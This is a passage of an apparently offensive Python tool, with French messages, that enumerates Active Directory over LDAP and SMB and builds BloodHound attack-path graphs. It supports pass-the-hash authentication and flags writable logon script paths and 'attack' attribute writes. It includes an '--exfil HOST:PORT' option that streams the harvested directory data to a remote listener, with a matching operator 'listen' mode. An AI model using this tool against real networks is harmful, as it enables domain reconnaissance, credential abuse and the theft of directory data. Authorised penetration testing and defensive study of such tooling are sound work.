        with zipfile.ZipFile(ext_zip, "w", zipfile.ZIP_DEFLATED) as z:
            z.write(SCHEMA_PATH, "schema.json")
        written = ext_zip
    return data_zip, written


# ---------------------------------------------------------------- main

def _collect_target(args, target):
    """Collecte LDAP et scripts GPO sur une cible, sans rien ecrire."""
    domain = args.domain
    if not domain:
        domain = discover_domain(target, args.ldaps)
        if not domain:
            sys.exit("domaine illisible en anonyme sur %s : passe --domain DOMAIN.LOCAL" % target)
        log("[+] domaine detecte sans authentification : %s" % domain)
    conn = ldap_bind(target, args.user, args.password, domain, args.ldaps)
    base_dn, cfg_nc, _root = discover_contexts(conn)
    if args.domain:
        domain = args.domain
    log("[+] domaine %s / base %s" % (domain, base_dn))

    attrmap, rightsmap = {}, {}
    if args.mode in ("objects", "all"):
        attrmap = load_attribute_map(conn, cfg_nc)
        rightsmap = load_rights_map(conn, cfg_nc)
        log("[+] schema : %d attributs, %d droits etendus" % (len(attrmap), len(rightsmap)))

    objs, ldif = collect_objects(conn, base_dn)
    for o in objs:
        o["domain"] = domain
    log("[+] %d objets" % len(objs))

    gpo_scripts = []
    if not args.no_gpo:
        creds = {"dc": target, "domain": domain, "user": args.user,
                 "password": args.password, "lmhash": args.lmhash, "nthash": args.nthash}
        pool = SmbPool(creds)
        try:
            gpo_scripts = collect_gpo_scripts(conn, base_dn, creds, pool)
        finally:
            pool.close()
        for g in gpo_scripts:
            g["domain"] = domain
        if gpo_scripts:
            log("[+] %d script(s) pousse(s) par GPO" % len(gpo_scripts))

    conn.unbind()
    return {"domain": domain, "objs": objs, "ldif": ldif,
            "attrmap": attrmap, "rightsmap": rightsmap, "gpo": gpo_scripts}


def main():
    global STREAM, SCHEMA_PATH
    ap = argparse.ArgumentParser(description="Collecte AD -> OpenGraph BloodHound, one-shot.")
    ap.add_argument("--dc", help="IP ou hostname du DC (plusieurs, separes par une virgule)")
    ap.add_argument("--domain", default=None, help="detecte via rootDSE si absent")
    ap.add_argument("-u", "--user")
    ap.add_argument("-p", "--password", default="")
    ap.add_argument("-H", "--hashes", default="", help="LMHASH:NTHASH (SMB)")
    ap.add_argument("--ldaps", action="store_true", help="LDAP sur 636")
    ap.add_argument("--threads", type=int, default=8, help="lectures SMB en parallele")
    ap.add_argument("--no-gpo", action="store_true", help="ignorer les scripts GPO")
    ap.add_argument("--mode", choices=["paths", "objects", "all"], default="all")
    ap.add_argument("--no-acl", action="store_true", help="aucun acces SMB")
    ap.add_argument("--out", default="payload.json")
    ap.add_argument("--ldif", default=None, help="ecrit aussi un dump LDIF")
    ap.add_argument("--zip", action="store_true", help="ecrit aussi les .zip d'ingestion")
    ap.add_argument("--schema", default=SCHEMA_PATH, help="definition de l'extension")
    ap.add_argument("--bloodhound", default=None, help="URL de base, ex https://bh.local")
    ap.add_argument("--bh-user", default=None, help="compte BloodHound")
    ap.add_argument("--bh-pass", default=None, help="mot de passe BloodHound")
    ap.add_argument("--bh-token", default=None, help="JWT deja obtenu (saute le login)")
    ap.add_argument("--exfil", default=None, help="HOST:PORT, stream les resultats")
    ap.add_argument("--listen", type=int, default=None, help="mode operateur : ecoute")
    args = ap.parse_args()

    if args.listen:
        listen(args.listen)
        return

    if args.schema:
        SCHEMA_PATH = args.schema

    if not args.dc or not args.user:
        sys.exit("--dc et -u sont requis (ou --listen PORT)")

    if args.exfil:
        STREAM = Stream(args.exfil)

    args.lmhash = args.nthash = ""
    if args.hashes:
        parts = args.hashes.split(":")
        if len(parts) != 2:
            sys.exit("-H attend LMHASH:NTHASH")
        args.lmhash, args.nthash = parts

    targets = [t for t in args.dc.replace(",", " ").split() if t]
    results = [_collect_target(args, t) for t in targets]

    objs, ldifs, gpos, attrmap, rightsmap = [], [], [], {}, {}
    for r in results:
        objs += r["objs"]
        ldifs.append(r["ldif"])
        gpos += r["gpo"]
        attrmap.update(r["attrmap"])
        rightsmap.update(r["rightsmap"])
    domains = sorted({r["domain"] for r in results})
    domain = results[0]["domain"]
    if len(domains) > 1:
        log("[+] %d domaines collectes : %s" % (len(domains), ", ".join(domains)))

    creds = {"dc": targets[0], "domain": domain, "user": args.user,
             "password": args.password, "lmhash": args.lmhash, "nthash": args.nthash}

    payload, paths_seen = build_payload(
        objs, domain, creds, attrmap, rightsmap,
        paths=args.mode in ("paths", "all"),
        objects=args.mode in ("objects", "all"),
        read_acls=not args.no_acl,
        threads=args.threads,
        gpo_scripts=gpos)

    text = json.dumps(payload, indent=2)
    with open(args.out, "w") as fh:
        fh.write(text)
    if STREAM:
        STREAM.send({"t": "payload", "n": os.path.basename(args.out), "d": text})

    if args.ldif:
        ldif = "\n".join(ldifs)
        with open(args.ldif, "w") as fh:
            fh.write(ldif)
        if STREAM:
            STREAM.send({"t": "ldif", "n": os.path.basename(args.ldif), "d": ldif})
        log("[+] ldif -> %s" % args.ldif)

    if args.zip:
        data_zip, ext_zip = write_zips(args.out, text)
        log("[+] archive de donnees  -> %s" % data_zip)
        if ext_zip:
            log("[+] archive d'extension -> %s" % ext_zip)

    kinds = {}
    for e in payload["graph"]["edges"]:
        kinds[e["kind"]] = kinds.get(e["kind"], 0) + 1

    log("[+] %d noeuds, %d aretes -> %s"
        % (len(payload["graph"]["nodes"]), len(payload["graph"]["edges"]), args.out))
    for k, v in sorted(kinds.items(), key=lambda x: -x[1]):
        log("    %-28s %d" % (k, v))

    writable = [n for n in paths_seen.values() if n["properties"]["writable_by"]]
    if writable:
        log("[+] chemins de logon inscriptibles : %d" % len(writable))
        for n in writable[:20]:
            log("    %s" % n["properties"]["path"][:90])

    sinister = [e for e in payload["graph"]["edges"]
                if e["kind"] == "LogonPath_WriteAttr" and e["properties"].get("attack")]
    if sinister:
        log("[+] ecritures d'attribut a impact : %d" % len(sinister))
        for e in sinister[:20]:
            log("    %s -> %s (%s)"
                % (e["properties"]["attribute"],
                   e["end"]["property_matchers"][0]["value"],
                   e["properties"]["attack"]))

    if args.bloodhound:
        base = args.bloodhound.rstrip("/")
        token = args.bh_token
        if not token:
            if not (args.bh_user and args.bh_pass):
                sys.exit("--bloodhound demande --bh-user/--bh-pass (ou --bh-token)")
            token = bh_login(base, args.bh_user, args.bh_pass)
            log("[+] authentifie sur %s" % base)
        bh_install_schema(base, token, SCHEMA_PATH)
        bh_upload(base, token, os.path.basename(args.out), text.encode(), "application/json")

    if STREAM:
        STREAM.close()


if __name__ == "__main__":
    main()
